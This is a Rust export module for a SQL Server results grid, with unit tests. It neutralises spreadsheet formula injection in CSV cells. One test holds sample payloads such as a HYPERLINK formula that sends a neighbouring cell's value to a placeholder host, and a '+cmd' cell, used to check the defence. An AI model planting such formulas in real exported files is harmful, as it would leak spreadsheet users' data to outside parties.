//! Immutable views of loaded results. File and clipboard writers never query SQL Server.
mod excel;
use crate::storage::IoContext;
use crate::{
    grid::{Grid, Row, Value},
    storage::Result,
};
use std::{
    collections::{HashMap, HashSet},
    fs,
    io::{self, BufWriter, Write},
    path::{Path, PathBuf},
    sync::Arc,
    time::SystemTime,
};

#[derive(Default, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Separator {
    #[default]
    Comma,
    Semicolon,
    Tab,
}
#[derive(Default, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Options {
    pub separator: Separator,
    pub omit_headers: bool,
    pub bom: bool,
    pub compact: bool,
}

#[derive(Default, Clone)]
pub struct Progress(Arc<std::sync::atomic::AtomicUsize>);
impl Progress {
    pub fn cancel(&self) {
        self.0
            .store(usize::MAX, std::sync::atomic::Ordering::Relaxed);
    }
    pub fn rows(&self) -> usize {
        self.0.load(std::sync::atomic::Ordering::Relaxed)
    }
    fn check(&self, n: usize) -> io::Result<()> {
        if self.0.fetch_max(n, std::sync::atomic::Ordering::Relaxed) == usize::MAX {
            return Err(io::Error::other("Export cancelled"));
        }
        Ok(())
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum RowFormat {
    Csv,
    Json,
    Insert,
}
pub struct View {
    options: Options,
    progress: Progress,
    rows: Vec<Arc<Row>>,
    cols: Vec<usize>,
    names: Vec<String>,
}

impl View {
    pub fn current_row(grid: &Grid) -> Option<Self> {
        let cols = grid.order();
        Some(Self {
            rows: vec![grid.rows[*grid.visible.get(grid.row)?].clone()],
            names: cols.iter().map(|&i| grid.cols[i].name.clone()).collect(),
            cols,
            options: Default::default(),
            progress: Progress::default(),
        })
    }
    pub fn row_text(&self, format: RowFormat) -> Result<String> {
        if self.rows.len() != 1 {
            return Err("Select one row.".into());
        }
        let mut buf = Vec::new();
        match format {
            RowFormat::Csv => self.delimited(&mut buf, true),
            RowFormat::Json => self.json(&mut buf),
            RowFormat::Insert => {
                let names = self
                    .names
                    .iter()
                    .map(|s| crate::db::quote(s))
                    .collect::<Vec<_>>()
                    .join(", ");
                let values = self
                    .cols
                    .iter()
                    .map(|&i| match &self.rows[0][i] {
                        Value::Null => "NULL".into(),
                        Value::Bit(v) => u8::from(*v).to_string(),
                        Value::Binary(bytes) => bytes.literal().to_owned(),
                        v if v.is_numeric() => v.raw(),
                        v => format!("N'{}'", v.raw().replace('\'', "''")),
                    })
                    .collect::<Vec<_>>()
                    .join(", ");
                return Ok(format!(
                    "INSERT INTO [target_table] ({names}) VALUES ({values});"
                ));
            }
        }
        .io_context("Cannot format row.")?;
        String::from_utf8(buf).map_err(|_| "Cannot format row.".into())
    }

    pub fn all(grid: &Grid) -> Self {
        let cols = grid.order();
        Self {
            options: Default::default(),
            progress: Default::default(),
            rows: grid.visible.iter().map(|&i| grid.rows[i].clone()).collect(),
            names: cols.iter().map(|&i| grid.cols[i].name.clone()).collect(),
            cols,
        }
    }

    pub fn selection(grid: &Grid) -> Option<Self> {
        if grid.visible.is_empty() {
            return None;
        }
        let (range, cols) = grid.selection();
        Some(Self {
            options: Default::default(),
            progress: Default::default(),
            rows: range.map(|r| grid.rows[grid.visible[r]].clone()).collect(),
            names: cols.iter().map(|&i| grid.cols[i].name.clone()).collect(),
            cols,
        })
    }

    /// Sum the original numeric values, never formatted cells or numeric-looking text.
    pub fn sum(&self) -> Result<String> {
        use bigdecimal::BigDecimal;
        let mut total = BigDecimal::default();
        let mut numeric = 0;
        let mut nulls = 0;
        let mut approximate = false;
        for row in &self.rows {
            for &col in &self.cols {
                total += match &row[col] {
                    Value::Number(n) => BigDecimal::from(*n),
                    Value::Decimal { units, scale } => {
                        BigDecimal::new((*units).into(), (*scale).into())
                    }
                    v @ (Value::Float(_) | Value::Real(_)) => {
                        approximate = true;
                        v.raw()
                            .parse::<BigDecimal>()
                            .map_err(|_| "Cannot sum non-finite numbers.")?
                    }
                    Value::Null => {
                        nulls += 1;
                        continue;
                    }
                    _ => continue,
                };
                numeric += 1;
            }
        }
        let count = self.rows.len() * self.cols.len();
        let unit = if count == 1 { "cell" } else { "cells" };
        let other = count - numeric - nulls;
        let value = if numeric == 0 {
            "No numeric values".into()
        } else if approximate {
            format!("≈ {} (includes floating point)", total.normalized())
        } else {
            total.to_plain_string()
        };
        Ok(format!(
            "Sum   {value}\n\n{count} {unit} selected · {numeric} numeric\nIgnored   {nulls} NULL · {other} non-numeric"
        ))
    }

    pub fn clipboard(&self, out: &mut impl Write) -> io::Result<()> {
        if self.rows.len() == 1 && self.cols.len() == 1 {
            return out.write_all(self.rows[0][self.cols[0]].raw().as_bytes());
        }
        self.delimited(out, false)
    }

    fn delimited(&self, out: &mut impl Write, csv: bool) -> io::Result<()> {
        let delimiter = match (csv, self.options.separator) {
            (false, _) | (_, Separator::Tab) => b"\t",
            (_, Separator::Comma) => b",",
            (_, Separator::Semicolon) => b";",
        };
        if csv && self.options.bom {
            out.write_all(b"\xef\xbb\xbf")?
        }
        if csv && !self.options.omit_headers {
            for (i, name) in self.names.iter().enumerate() {
                if i > 0 {
                    out.write_all(delimiter)?;
                }
                quoted(out, &inert(name))?;
            }
            out.write_all(b"\r\n")?;
        }
        for (r, row) in self.rows.iter().enumerate() {
            self.progress.check(r)?;
            if !csv && r > 0 {
                out.write_all(b"\n")?;
            }
            for (i, &col) in self.cols.iter().enumerate() {
                if i > 0 {
                    out.write_all(delimiter)?;
                }
                match &row[col] {
                    Value::Null => out.write_all(b"NULL")?,
                    Value::Number(n) => write!(out, "{n}")?,
                    Value::Binary(bytes) if csv => quoted(out, bytes.literal())?,
                    Value::Binary(bytes) => out.write_all(bytes.literal().as_bytes())?,
                    Value::Text(s) if csv => quoted(out, &inert(s))?,
                    Value::Text(s) if s == "NULL" || s.contains(['\t', '\r', '\n', '"']) => {
                        quoted(out, s)?
                    }
                    Value::Text(s) => out.write_all(s.as_bytes())?,
                    v if csv => quoted(out, &v.raw())?,
                    v => out.write_all(v.raw().as_bytes())?,
                }
            }
            if csv {
                out.write_all(b"\r\n")?;
            }
        }
        Ok(())
    }

    fn json(&self, out: &mut impl Write) -> io::Result<()> {
        let keys = unique_names(&self.names);
        out.write_all(b"[")?;
        for (r, row) in self.rows.iter().enumerate() {
            if r > 0 {
                out.write_all(b",")?;
            }
            self.progress.check(r)?;
            out.write_all(if self.options.compact { b"{" } else { b"\n  {" })?;
            for (i, &col) in self.cols.iter().enumerate() {
                if i > 0 {
                    out.write_all(b",")?;
                }
                serde_json::to_writer(&mut *out, &keys[i])?;
                out.write_all(b":")?;
                match &row[col] {
                    Value::Null => out.write_all(b"null")?,
                    Value::Number(n) => write!(out, "{n}")?,
                    Value::Binary(bytes) => serde_json::to_writer(&mut *out, bytes.literal())?,
                    Value::Text(s) => serde_json::to_writer(&mut *out, s)?,
                    v => serde_json::to_writer(&mut *out, &v.raw())?,
                }
            }
            out.write_all(b"}")?;
        }
        out.write_all(if self.options.compact { b"]" } else { b"\n]\n" })
    }
}

// Spreadsheets run CSV cells that start with these characters as formulas,
// even when quoted. Prefix text, never numbers, so it stays inert (OWASP).
fn inert(s: &str) -> std::borrow::Cow<'_, str> {
    if s.starts_with(['=', '+', '-', '@', '\t', '\r']) {
        format!("'{s}").into()
    } else {
        s.into()
    }
}

fn quoted(out: &mut impl Write, s: &str) -> io::Result<()> {
    out.write_all(b"\"")?;
    for (i, part) in s.split('"').enumerate() {
        if i > 0 {
            out.write_all(b"\"\"")?;
        }
        out.write_all(part.as_bytes())?;
    }
    out.write_all(b"\"")
}

// Reserve explicit aliases up front and each generated key as we assign it.
fn unique_names(names: &[String]) -> Vec<String> {
    let mut reserved: HashSet<_> = names.iter().cloned().collect();
    let mut seen = HashSet::new();
    let mut suffixes = HashMap::new();
    names
        .iter()
        .enumerate()
        .map(|(i, name)| {
            if !name.is_empty() && seen.insert(name) {
                return name.clone();
            }
            let base = if name.is_empty() {
                format!("column_{}", i + 1)
            } else {
                name.clone()
            };
            if reserved.insert(base.clone()) {
                return base;
            }
            let suffix = suffixes.entry(base.clone()).or_insert(1usize);
            loop {
                *suffix += 1;
                let key = format!("{base}_{suffix}");
                if reserved.insert(key.clone()) {
                    return key;
                }
            }
        })
        .collect()
}

#[derive(PartialEq)]
struct Stamp {
    modified: SystemTime,
    size: u64,
    #[cfg(unix)]
    inode: (u64, u64),
}

fn stamp(path: &Path) -> Result<Option<Stamp>> {
    let err = "Cannot check export path.";
    let meta = match fs::symlink_metadata(path) {
        Ok(m) if m.is_file() => m,
        Ok(_) => return Err("Choose a regular file, not a link or directory.".into()),
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(crate::storage::Error::io(err, e)),
    };
    Ok(Some(Stamp {
        modified: meta.modified().io_context(err)?,
        size: meta.len(),
        #[cfg(unix)]
        inode: {
            use std::os::unix::fs::MetadataExt;
            (meta.dev(), meta.ino())
        },
    }))
}

#[derive(Clone, Copy, PartialEq, Eq)]
pub enum Format {
    Csv,
    Json,
    Excel,
}

impl Format {
    /// Resolve the file type for the dialog and writer without accessing the filesystem.
    pub fn from_path(path: &Path) -> Option<Self> {
        match path.extension().and_then(|s| s.to_str()) {
            Some(ext) if ext.eq_ignore_ascii_case("csv") => Some(Self::Csv),
            Some(ext) if ext.eq_ignore_ascii_case("json") => Some(Self::Json),
            Some(ext) if ext.eq_ignore_ascii_case("xlsx") => Some(Self::Excel),
            _ => None,
        }
    }
}

pub struct Destination {
    pub path: PathBuf,
    format: Format,
    before: Option<Stamp>,
}

impl Destination {
    pub fn check(path: PathBuf) -> Result<Self> {
        let path = crate::expand_home(path)?;
        let format = Format::from_path(&path).ok_or("Use a .csv, .json or .xlsx file name.")?;
        let before = stamp(&path)?;
        Ok(Self {
            path,
            format,
            before,
        })
    }

    pub fn exists(&self) -> bool {
        self.before.is_some()
    }

    pub fn save(self, view: View) -> Result<usize> {
        self.save_with(view, Options::default(), Progress::default())
    }

    pub fn save_with(self, mut view: View, options: Options, progress: Progress) -> Result<usize> {
        view.options = options;
        view.progress = progress.clone();
        let written = self.write(view);
        match written {
            Err(_) if progress.rows() == usize::MAX => Err("Export cancelled.".into()),
            other => other,
        }
    }
    fn write(self, view: View) -> Result<usize> {
        let dir = self
            .path
            .parent()
            .filter(|p| !p.as_os_str().is_empty())
            .unwrap_or(Path::new("."));
        let err = "Cannot write export file.";
        let mut file = tempfile::NamedTempFile::new_in(dir)
            .io_context("Cannot create temporary export file.")?;
        {
            let mut out = BufWriter::new(&mut file);
            match self.format {
                Format::Csv => view.delimited(&mut out, true).io_context(err)?,
                Format::Json => view.json(&mut out).io_context(err)?,
                Format::Excel => view.excel(&mut out)?,
            }
            out.flush().io_context(err)?;
        }
        view.progress.check(view.rows.len()).io_context(err)?;
        if self.exists() {
            const CHANGED: &str = "File changed. Export again.";
            let _locked = crate::storage::lock_replacement(&self.path, CHANGED)?;
            if stamp(&self.path)? != self.before {
                return Err(CHANGED.into());
            }
            file.persist(self.path).io_context(err)?;
        } else {
            file.persist_noclobber(self.path)
                .io_context("Cannot create file.")?;
        }
        Ok(view.rows.len())
    }
}

#[cfg(test)]
mod properties;

#[cfg(test)]
mod tests {
    use super::*;
    use crate::grid::Column;

    #[test]
    fn export_resolves_only_a_leading_home_component() {
        let home = std::env::home_dir().unwrap();
        for name in ["hej.csv", "my data.json"] {
            assert_eq!(
                crate::expand_home(PathBuf::from("~").join(name)).unwrap(),
                home.join(name)
            );
        }
        for name in ["~name.csv", "reports/~/hej.json", "./~/hej.csv"] {
            assert_eq!(crate::expand_home(name.into()).unwrap(), Path::new(name));
        }
    }

    #[test]
    fn insert_template_preserves_binary_cells_and_quotes_hex_looking_text() {
        use crate::db::{LIMIT, value};
        use mssql_rs::{ColumnValues as Cell, Row};
        let row = Row::from_tds(
            &[],
            vec![Cell::Bytes(vec![0, 255, 16]), Cell::Bytes(vec![])],
        );
        assert_eq!(value(&row, 0, 7), Err(LIMIT));
        assert_eq!(value(&row, 1, 1), Err(LIMIT));
        let grid = Grid::new(
            ["Payload", "Empty", "Missing", "Note"]
                .map(|name| Column::new(name, "sql_variant", 12))
                .into(),
            vec![vec![
                value(&row, 0, 8).unwrap(),
                value(&row, 1, 2).unwrap(),
                Value::Null,
                Value::Text("0x00FF10".into()),
            ]],
        );
        let view = View::current_row(&grid).unwrap();
        assert_eq!(
            view.row_text(RowFormat::Insert).unwrap(),
            "INSERT INTO [target_table] ([Payload], [Empty], [Missing], [Note]) VALUES (0x00FF10, 0x, NULL, N'0x00FF10');"
        );
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&view.row_text(RowFormat::Json).unwrap())
                .unwrap(),
            serde_json::json!([{"Payload":"0x00FF10","Empty":"0x","Missing":null,"Note":"0x00FF10"}])
        );
        assert!(
            view.row_text(RowFormat::Csv)
                .unwrap()
                .ends_with("\"0x00FF10\",\"0x\",NULL,\"0x00FF10\"\r\n")
        );
    }

    #[test]
    fn csv_keeps_text_out_of_spreadsheet_formulas() {
        use Value::*;
        let grid = Grid::new(
            vec![
                Column::new("=Name", "nvarchar", 8),
                Column::new("Amount", "int", 8),
            ],
            vec![
                vec![Text("=HYPERLINK(\"http://x/?\"&A2)".into()), Number(-5)],
                vec![
                    Text("+cmd".into()),
                    Decimal {
                        units: -15,
                        scale: 1,
                    },
                ],
                vec![Text("-2+3".into()), Float(-1.5)],
                vec![Text("@SUM(A1)".into()), Null],
                vec![Text("\tx".into()), Number(1)],
                vec![Text("a=b".into()), Number(2)],
            ],
        );
        let view = View::all(&grid);
        let mut csv = Vec::new();
        view.delimited(&mut csv, true).unwrap();
        assert_eq!(
            String::from_utf8(csv).unwrap(),
            "\"'=Name\",\"Amount\"\r\n\
             \"'=HYPERLINK(\"\"http://x/?\"\"&A2)\",-5\r\n\
             \"'+cmd\",\"-1.5\"\r\n\
             \"'-2+3\",\"-1.5\"\r\n\
             \"'@SUM(A1)\",NULL\r\n\
             \"'\tx\",1\r\n\
             \"a=b\",2\r\n"
        );
        let mut tsv = Vec::new();
        view.clipboard(&mut tsv).unwrap();
        // Copied text stays exact. The user pastes it deliberately.
        assert!(
            String::from_utf8(tsv)
                .unwrap()
                .contains("\n+cmd\t-1.5\n-2+3\t")
        );
    }

    #[test]
    fn json_keeps_all_values_for_duplicate_and_unnamed_columns() {
        let grid = Grid::new(
            vec![
                Column::new("column", "int", 8),
                Column::new("", "int", 8),
                Column::new("column", "int", 8),
            ],
            vec![vec![
                Value::Number(11),
                Value::Number(22),
                Value::Number(33),
            ]],
        );
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("result.json");
        Destination::check(path.clone())
            .unwrap()
            .save(View::all(&grid))
            .unwrap();
        let copied = View::current_row(&grid)
            .unwrap()
            .row_text(RowFormat::Json)
            .unwrap();
        let expected = serde_json::json!([{"column": 11, "column_2": 22, "column_3": 33}]);
        for json in [fs::read_to_string(path).unwrap(), copied] {
            assert_eq!(
                serde_json::from_str::<serde_json::Value>(&json).unwrap(),
                expected
            );
        }
    }

    #[test]
    fn json_preserves_later_aliases_and_unnamed_columns() {
        let names = ["column", "column", "", "column_2"].map(String::from);
        assert_eq!(
            unique_names(&names),
            ["column", "column_3", "column_3_2", "column_2"]
        );

        let names = ["", "column_1", "x", "x", "x_2", "x", ""].map(String::from);
        assert_eq!(
            unique_names(&names),
            [
                "column_1_2",
                "column_1",
                "x",
                "x_3",
                "x_2",
                "x_4",
                "column_7"
            ]
        );
    }

    #[test]
    fn missing_export_directory_is_reported_without_the_path() {
        let dir = tempfile::tempdir().unwrap();
        let dest = Destination::check(dir.path().join("private-folder/report.csv")).unwrap();
        let grid = Grid::new(vec![Column::new("Id", "int", 4)], vec![]);
        let error = dest.save(View::all(&grid)).unwrap_err();
        assert!(matches!(
            error,
            crate::storage::Error::Io {
                kind: io::ErrorKind::NotFound,
                ..
            }
        ));
        assert!(!error.to_string().contains("private-folder"));
    }

    #[test]
    fn concurrent_export_cannot_replace_a_locked_or_changed_destination() {
        let dir = tempfile::tempdir().unwrap();
        let grid = Grid::new(vec![Column::new("Id", "int", 4)], vec![]);
        for ext in ["csv", "json", "xlsx"] {
            let path = dir.path().join(format!("report.{ext}"));
            fs::write(&path, "original").unwrap();
            let check = || Destination::check(path.clone()).unwrap();
            let stale = check();
            let writer = fs::File::open(&path).unwrap();
            writer.lock().unwrap();
            let error = check().save(View::all(&grid)).unwrap_err();
            assert_eq!(error.message(), "File changed. Export again.");
            // Release explicitly. A concurrent fork may briefly retain the descriptor.
            writer.unlock().unwrap();
            drop(writer);
            assert_eq!(fs::read(&path).unwrap(), b"original");
            check().save(View::all(&grid)).unwrap();
            let saved = fs::read(&path).unwrap();
            assert!(stale.save(View::all(&grid)).is_err());
            assert_eq!(fs::read(&path).unwrap(), saved);
        }
    }

    #[test]
    fn a_new_file_cannot_clobber_a_late_arrival() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("report.csv");
        let dest = Destination::check(path.clone()).unwrap();
        assert!(!dest.exists());
        fs::write(&path, "external data").unwrap();
        let grid = Grid::new(vec![Column::new("Id", "int", 4)], vec![]);
        let error = dest.save(View::all(&grid)).unwrap_err();
        assert!(matches!(
            error,
            crate::storage::Error::Io {
                kind: io::ErrorKind::AlreadyExists,
                ..
            }
        ));
        assert!(error.to_string().contains("already exists"));
        assert_eq!(fs::read_to_string(&path).unwrap(), "external data");
        assert!(Destination::check(dir.path().join("test.sql")).is_err());
        #[cfg(unix)]
        {
            let link = dir.path().join("link.csv");
            std::os::unix::fs::symlink(path, &link).unwrap();
            assert!(Destination::check(link).is_err());
        }
        assert_eq!(
            fs::read_dir(dir.path())
                .unwrap()
                .filter_map(|f| f.ok())
                .filter(|f| f.file_type().unwrap().is_file())
                .count(),
            1
        );
    }
}
